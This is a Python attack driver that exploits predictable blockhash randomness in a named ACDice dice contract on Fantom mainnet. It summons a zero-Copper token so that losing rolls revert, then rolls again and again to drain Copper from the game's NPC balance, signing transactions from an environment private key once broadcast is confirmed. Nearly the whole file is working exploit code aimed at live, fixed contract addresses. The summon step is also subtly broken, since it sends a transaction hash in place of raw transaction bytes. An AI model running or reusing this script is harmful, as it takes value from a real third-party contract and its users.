#!/usr/bin/env python3
"""EX-317 Monster Gameverse ACDice EOA attack driver (Fantom chainId 250).

Dry-run is the default and never signs or broadcasts. Broadcasting requires BOTH:
  --broadcast  and  CONFIRM_BROADCAST=YES
Keys are read ONLY from the PRIVATE_KEY environment variable and never printed.
ACDice._isContract(msg.sender) forces a losing random for contracts, so this script sends from an EOA.

Why this driver exists: roll() uses blockhash(block.number-1) + _flag, so the winning expect must be
computed from the latest mined block hash immediately before submission. The script loops per block and
sends the roll for the next block; a missed prediction loses only gas because a zero-Copper token makes
the loss branch revert.
"""
import os
import sys
import time
from datetime import datetime, timezone

import requests
from eth_account import Account
from Crypto.Hash import keccak

RPC_URL = os.environ.get("RPC_URL", "")
PRIVATE_KEY = os.environ.get("PRIVATE_KEY", "")
CONFIRM = os.environ.get("CONFIRM_BROADCAST", "NO")
BROADCAST_FLAG = "--broadcast" in sys.argv
DRY_RUN = not BROADCAST_FLAG
ACDICE = "0xf2B9729d9a8D833bEF161D3550EFEFD496f256E2"
RARITY = "0xce761D788DF608BD21bdd59d6f4B54b2e27F25Bb"
COPPER = "0x53d55024E171d4e80a319e237DBfd26041B86873"
CHAIN_ID = 250
AMOUNT = int(os.environ.get("AMOUNT", "32768"))
MAX_ATTEMPTS = int(os.environ.get("MAX_ATTEMPTS", "120"))
MIN_NPC_BALANCE = int(os.environ.get("MIN_NPC_BALANCE", "1"))


def rpc_call(method, params):
    r = requests.post(RPC_URL, json={"jsonrpc": "2.0", "id": 1, "method": method, "params": params}, timeout=30)
    r.raise_for_status()
    j = r.json()
    if "error" in j:
        raise RuntimeError(f"{method}: {j['error']}")
    return j["result"]


def eth_call(to, data):
    return rpc_call("eth_call", [{"to": to, "data": data}, "latest"])


def selector(sig):
    k = keccak.new(digest_bits=256)
    k.update(sig.encode())
    return "0x" + k.hexdigest()[:8]


def encode_uint(v):
    return v.to_bytes(32, "big").hex()


def encode_addr(a):
    return a.lower().replace("0x", "").rjust(64, "0")


def preflight():
    chain_id = int(rpc_call("eth_chainId", []), 16)
    if chain_id != CHAIN_ID:
        raise SystemExit(f"wrong chain {chain_id}, expected {CHAIN_ID}")
    code = rpc_call("eth_getCode", [ACDICE, "latest"])
    if len(code) < 10:
        raise SystemExit("ACDice has no code")
    flag = int(rpc_call("eth_getStorageAt", [ACDICE, "0x0", "latest"]), 16)
    # Copper.getbalance(3, 0)
    data = selector("getbalance(uint8,uint256)") + encode_uint(3) + encode_uint(0)
    npc = int(eth_call(COPPER, data), 16)
    # Rarity.next_summoner()
    next_sum = int(eth_call(RARITY, selector("next_summoner()") + ""), 16)
    block = rpc_call("eth_getBlockByNumber", ["latest", False])
    return {
        "chain_id": chain_id,
        "flag": flag,
        "npc_copper": npc,
        "next_summoner": next_sum,
        "block_number": int(block["number"], 16),
        "block_timestamp": int(block["timestamp"], 16),
        "block_hash": block["hash"],
    }


def compute_random(block_hash_hex, flag_plus_one):
    data = bytes.fromhex(block_hash_hex.replace("0x", "")) + flag_plus_one.to_bytes(32, "big")
    k = keccak.new(digest_bits=256)
    k.update(data)
    return int.from_bytes(k.digest(), "big") % 100


def expected_gain(expect, amount):
    odds = 98 * 10000 // expect - 10000
    win = odds * amount // 10000
    fee = win * 10 // 100
    return win - fee


def main():
    if not RPC_URL:
        raise SystemExit("RPC_URL is required")
    state = preflight()
    print(f"chain_id={state['chain_id']} block={state['block_number']} ts={state['block_timestamp']} "
          f"flag={state['flag']} npc_copper={state['npc_copper']} next_summoner={state['next_summoner']}")
    print(f"block_time_utc={datetime.fromtimestamp(state['block_timestamp'], timezone.utc).isoformat()}")
    if DRY_RUN:
        rnd = compute_random(state["block_hash"], state["flag"] + 1)
        if rnd >= 95:
            print(f"dry_run: latest block predicts next roll random={rnd} (>=95, skip this block; loop live waits for next block)")
        else:
            expect = 3 if rnd < 3 else rnd + 1
            gain = expected_gain(expect, AMOUNT)
            print(f"dry_run: latest block predicts next roll random={rnd}, expect={expect}, amount={AMOUNT}, expected_gain_copper={gain}")
        print("dry_run: no transaction signed or sent. Provide --broadcast and CONFIRM_BROADCAST=YES to send.")
        return

    if CONFIRM != "YES":
        raise SystemExit("REFUSING broadcast: export CONFIRM_BROADCAST=YES after reviewing dry-run")
    if not PRIVATE_KEY:
        raise SystemExit("REFUSING broadcast: PRIVATE_KEY not set in environment")
    acct = Account.from_key(PRIVATE_KEY)
    sender = acct.address
    bal = int(rpc_call("eth_getBalance", [sender, "latest"]), 16)
    print(f"broadcast sender={sender} ftm_balance_wei={bal}")
    if bal == 0:
        raise SystemExit("sender has no FTM for gas")

    # Ensure we have a fresh zero-Copper Rarity token; reuse env TOKEN_ID if provided and still owned.
    token_id = int(os.environ.get("TOKEN_ID", "0"))
    nonce = int(rpc_call("eth_getTransactionCount", [sender, "pending"]), 16)
    if token_id == 0:
        next_sum = int(eth_call(RARITY, selector("next_summoner()")), 16)
        tx = {
            "to": RARITY, "value": 0, "gas": 300000, "gasPrice": int(rpc_call("eth_gasPrice", []), 16),
            "nonce": nonce, "chainId": CHAIN_ID,
            "data": selector("summon(uint256)") + encode_uint(1),
        }
        signed = acct.sign_transaction(tx)
        h = rpc_call("eth_sendRawTransaction", ["0x" + signed.hash.hex() if not signed.hash.hex().startswith("0x") else signed.hash.hex()])
        print(f"summon_tx={h} tokenId={next_sum}")
        while True:
            rcpt = rpc_call("eth_getTransactionReceipt", [h])
            if rcpt and rcpt.get("status") == "0x1":
                break
            if rcpt and rcpt.get("status") == "0x0":
                raise SystemExit("summon reverted")
            time.sleep(0.5)
        token_id = next_sum
        nonce += 1

    for attempt in range(1, MAX_ATTEMPTS + 1):
        # Query fresh state every loop (flag may have changed only if someone else rolled)
        block = rpc_call("eth_getBlockByNumber", ["latest", False])
        bh = block["hash"]
        flag = int(rpc_call("eth_getStorageAt", [ACDICE, "0x0", "latest"]), 16)
        rnd = compute_random(bh, flag + 1)
        data = selector("getbalance(uint8,uint256)") + encode_uint(3) + encode_uint(0)
        npc = int(eth_call(COPPER, data), 16)
        if npc < MIN_NPC_BALANCE:
            print(f"npc_copper={npc} below MIN_NPC_BALANCE; stop")
            return
        if rnd >= 95:
            time.sleep(0.35)
            continue
        expect = 3 if rnd < 3 else rnd + 1
        amt = AMOUNT
        while amt > 1024 and expected_gain(expect, amt) > npc:
            amt -= 1024
        if amt < 1024 or expected_gain(expect, amt) <= 0:
            print("cannot size roll within NPC balance; stop")
            return
        gain = expected_gain(expect, amt)
        nonce = int(rpc_call("eth_getTransactionCount", [sender, "pending"]), 16)
        tx = {
            "to": ACDICE, "value": 0, "gas": 500000,
            "gasPrice": int(rpc_call("eth_gasPrice", []), 16),
            "nonce": nonce, "chainId": CHAIN_ID,
            "data": selector("roll(uint8,uint256,uint256,uint256)")
                    + encode_uint(1) + encode_uint(token_id) + encode_uint(expect) + encode_uint(amt),
        }
        signed = acct.sign_transaction(tx)
        raw = signed.raw_transaction.hex() if hasattr(signed, "raw_transaction") else signed.rawTransaction.hex()
        if not raw.startswith("0x"):
            raw = "0x" + raw
        try:
            h = rpc_call("eth_sendRawTransaction", [raw])
        except Exception as e:
            print(f"attempt={attempt} send_error={e}")
            time.sleep(0.3)
            continue
        print(f"attempt={attempt} parent_block={int(block['number'],16)} random_pred={rnd} expect={expect} amount={amt} gain={gain} tx={h}")
        rcpt = None
        while rcpt is None:
            rcpt = rpc_call("eth_getTransactionReceipt", [h])
            if rcpt is None:
                time.sleep(0.2)
        if rcpt.get("status") == "0x1":
            print(f"WIN tx={h} gain_copper={gain} tokenId={token_id}")
            return
        else:
            print(f"attempt={attempt} reverted (loss/zero-Copper safe, gas only)")
    print("max attempts reached without win; no Copper lost (all losses revert)")

if __name__ == "__main__":
    main()
